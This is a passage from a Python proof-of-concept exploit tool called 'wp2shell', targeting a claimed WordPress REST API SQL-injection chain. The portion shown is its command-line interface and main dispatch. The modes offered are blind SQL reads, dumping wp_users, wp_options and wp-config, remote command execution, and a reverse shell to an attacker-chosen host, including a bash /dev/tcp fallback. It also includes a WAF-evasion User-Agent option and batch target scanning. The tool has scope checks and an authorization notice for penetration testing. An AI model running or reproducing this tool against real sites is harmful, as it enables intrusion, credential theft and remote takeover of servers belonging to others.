        prog="poc.py",
        description=(
            "wp2shell PoC -- detect, dump, or exploit CVE-2026-63030 + CVE-2026-60137 "
            "(WordPress REST API batch-route SQLi chain)"
        ),
        usage=(
            "poc.py TARGET_URL [-c COMMAND | --lhost HOST --auto-listen | --dump]\n"
            "       poc.py TARGET_URL [\"SELECT ...\"]\n"
            "       poc.py -l TARGETS_FILE [--out FILE] [--user-agent UA] [--scope-file SCOPE]"
        ),
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=(
            "Modes:\n"
            "  TARGET_URL                       detect-only (default)\n"
            "  TARGET_URL 'SELECT ...'          binary-blind scalar SQL read\n"
            "  TARGET_URL -c COMMAND            escalate to RCE and run COMMAND\n"
            "  TARGET_URL --lhost HOST --auto-listen   reverse shell (TLS listener)\n"
            "  TARGET_URL --dump                blind SQLi dump\n"
            "  -l TARGETS_FILE                  batch detect every URL in FILE\n\n"
            "Use only against systems you own or are explicitly authorized to test.\n"
            "Batch mode (-l) never escalates -- per-target escalation needs explicit args."
        ),
    )
    parser.add_argument(
        "target_url", nargs="?", help="single target base URL (e.g. https://example.com)"
    )
    parser.add_argument(
        "operand",
        nargs="?",
        help='binary-blind SQL scalar -- e.g. "SELECT DATABASE()"',
    )
    parser.add_argument(
        "-c",
        dest="command",
        metavar="COMMAND",
        help="escalate to RCE on the target, then run COMMAND",
    )
    parser.add_argument(
        "--lhost",
        dest="lhost",
        metavar="HOST",
        help="listener host for reverse shell",
    )
    parser.add_argument(
        "--lport",
        dest="lport",
        type=int,
        default=443,
        help="listener port for reverse shell (default 443)",
    )
    parser.add_argument(
        "--fallback-bash",
        dest="fallback_bash",
        action="store_true",
        help="use bash /dev/tcp reverse shell instead of python3+TLS",
    )
    parser.add_argument(
        "--auto-listen",
        dest="auto_listen",
        action="store_true",
        help="spawn an openssl s_server TLS listener automatically",
    )
    parser.add_argument(
        "--dump",
        dest="dump",
        action="store_true",
        help="blind SQLi exfil mode (wp_users, wp_options, wp-config)",
    )
    parser.add_argument(
        "--table",
        dest="table",
        metavar="TABLE",
        help="override table for --dump",
    )
    parser.add_argument(
        "--cols",
        dest="cols",
        metavar="C1,C2,...",
        help="override columns for --dump",
    )
    parser.add_argument(
        "--where",
        dest="where",
        metavar="CLAUSE",
        help="override WHERE clause for --dump",
    )
    parser.add_argument(
        "-l",
        "--targets-file",
        dest="targets_file",
        metavar="FILE",
        help="batch-scan every URL listed in FILE (detection only)",
    )
    parser.add_argument(
        "--out",
        dest="out_file",
        metavar="FILE",
        help="write JSON results to FILE",
    )
    parser.add_argument(
        "--scope-file",
        dest="scope_file",
        metavar="FILE",
        help="scope.json path (optional) -- out-of-scope targets are skipped",
    )
    parser.add_argument(
        "--engagement-slug",
        dest="engagement_slug",
        metavar="SLUG",
        help="engagement slug for routed logs/evidence output",
    )
    parser.add_argument(
        "--user-agent",
        dest="user_agent",
        metavar="UA",
        help="override the default urllib User-Agent (helps past WAFs)",
    )
    parser.add_argument(
        "--timeout",
        type=int,
        default=30,
        help="per-request HTTP timeout in seconds (default 30)",
    )
    parser.add_argument(
        "--dump-limit",
        dest="dump_limit",
        type=int,
        default=1000,
        help="maximum rows per table in --dump (default 1000)",
    )
    return parser


def _mutual_exclusion(parser, args):
    exclusive = [args.command, args.lhost, args.operand, args.dump]
    if sum(1 for x in exclusive if x is not None and x is not False) > 1:
        parser.error(
            "-c COMMAND, --lhost HOST, operand 'SELECT ...', and --dump are mutually exclusive"
        )
    if args.auto_listen and not args.lhost:
        parser.error("--auto-listen requires --lhost")
    if args.fallback_bash and not args.lhost:
        parser.error("--fallback-bash requires --lhost")
    if args.table or args.cols or args.where:
        if not args.dump:
            parser.error("--table/--cols/--where require --dump")
        if args.table and not args.cols:
            parser.error("--table requires --cols")


def main(argv):
    signal.signal(signal.SIGINT, _signal_handler)
    parser = build_parser()
    args = parser.parse_args(argv)

    if not shutil.which("openssl"):
        if args.auto_listen:
            print("[-] openssl binary not found", file=sys.stderr)
            return 1

    _mutual_exclusion(parser, args)

    scope = None
    if args.scope_file:
        try:
            scope = load_scope(args.scope_file)
        except Exception as exc:
            print(f"[-] failed to load scope file: {exc}", file=sys.stderr)
            return 1

    if args.targets_file:
        if args.target_url or args.operand or args.command or args.lhost or args.dump:
            parser.error(
                "-l/--targets-file cannot be combined with single-target args"
            )
        return run_batch(
            args.targets_file,
            args.timeout,
            args.out_file,
            args.user_agent,
            scope,
            args.engagement_slug,
        )

    if args.target_url and scope and not in_scope(args.target_url, scope):
        print(f"[-] out of scope, skipped: {args.target_url}", file=sys.stderr)
        return 3

    if args.dump:
        if not args.target_url:
            parser.error("--dump requires a TARGET_URL")
        session = Wp2ShellSession(
            args.target_url, timeout=args.timeout, user_agent=args.user_agent
        )
        if not session.calibrate():
            print("[-] not vulnerable", file=sys.stderr)
            return 1
        print(f"[+] vulnerable: {session.fast:.3f}s/{session.slow:.3f}s")
        return run_dump(
            session,
            args.table,
            args.cols,
            args.where,
            args.dump_limit,
            args.out_file,
            args.engagement_slug,
        )

    if args.lhost is not None:
        if not args.target_url:
            parser.error("--lhost requires a TARGET_URL")
        if args.operand:
            parser.error("--lhost is mutually exclusive with operand 'SELECT ...'")
        proc = None
        try:
            if args.auto_listen:
                print(f"[*] starting TLS listener on {args.lhost}:{args.lport}")
                proc, cert_path, key_path = start_tls_listener(args.lhost, args.lport)
                print(f"[*] listener ready on {args.lhost}:{args.lport}")
                print("[*] verifying listener reachability...")
                verify_listener_reachable(args.lhost, args.lport)
            session = Wp2ShellSession(
                args.target_url, timeout=args.timeout, user_agent=args.user_agent
            )
            if not session.calibrate():
                print("[-] not vulnerable", file=sys.stderr)
                return 1
            print(f"[+] vulnerable: {session.fast:.3f}s/{session.slow:.3f}s")
            reverse_shell = {"lhost": args.lhost, "lport": args.lport}
            session.escalate(
                lhost=args.lhost,
                lport=args.lport,
                fallback_bash=args.fallback_bash,
            )
            evidence = _evidence_block(
                session.base_url,
                plugin_slug=getattr(session, "_last_plugin_slug", None),
                reverse_shell=reverse_shell,
                scope_check="passed" if scope else "no_scope_file",
            )
            out_path = _resolve_out_path(args)
            if out_path:
                _write_atomic(out_path, {"evidence": evidence})
                print(f"[*] evidence saved to {out_path}")
            if args.engagement_slug and args.out_file:
                copy_path = _engagement_out_path(args.engagement_slug)
                _write_atomic(copy_path, {"evidence": evidence})
                print(f"[*] engagement copy saved to {copy_path}")
        except Wp2ShellError as exc:
            print(f"[-] escalation failed: {exc}", file=sys.stderr)
            return 1
        finally:
            if args.auto_listen:
                stop_tls_listener()
        return 0

    if args.command is not None:
        if not args.target_url:
            parser.error("-c COMMAND requires a TARGET_URL")
        if args.operand:
            parser.error("-c TARGET_URL COMMAND -- operand SQL is mutually exclusive")
        session = Wp2ShellSession(
            args.target_url, timeout=args.timeout, user_agent=args.user_agent
        )
        if not session.calibrate():
            print("[-] not vulnerable", file=sys.stderr)
            return 1
        print(f"[+] vulnerable: {session.fast:.3f}s/{session.slow:.3f}s")
        try:
            session.escalate(command=args.command)
            evidence = _evidence_block(
                session.base_url,
                command=args.command,
                scope_check="passed" if scope else "no_scope_file",
            )
            out_path = _resolve_out_path(args)
            if out_path:
                _write_atomic(out_path, {"evidence": evidence})
                print(f"[*] evidence saved to {out_path}")
            if args.engagement_slug and args.out_file:
                copy_path = _engagement_out_path(args.engagement_slug)
                _write_atomic(copy_path, {"evidence": evidence})
                print(f"[*] engagement copy saved to {copy_path}")
        except Wp2ShellError as exc:
            print(f"[-] escalation failed: {exc}", file=sys.stderr)
            return 1
        return 0

    if args.operand is not None:
        if not args.target_url:
            parser.error("operand 'SELECT ...' requires a TARGET_URL")
        session = Wp2ShellSession(
            args.target_url, timeout=args.timeout, user_agent=args.user_agent
        )
        if not session.calibrate():
            print("[-] not vulnerable", file=sys.stderr)
            return 1
        print(f"[+] vulnerable: {session.fast:.3f}s/{session.slow:.3f}s")
        print(session.getscalar(args.operand, 64))
        return 0

    if args.target_url:
        parser.error(
            "TARGET_URL requires one of: -c COMMAND, --lhost HOST, --dump, "
            "or operand 'SELECT ...'"
        )

    parser.print_help()
    return 2


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
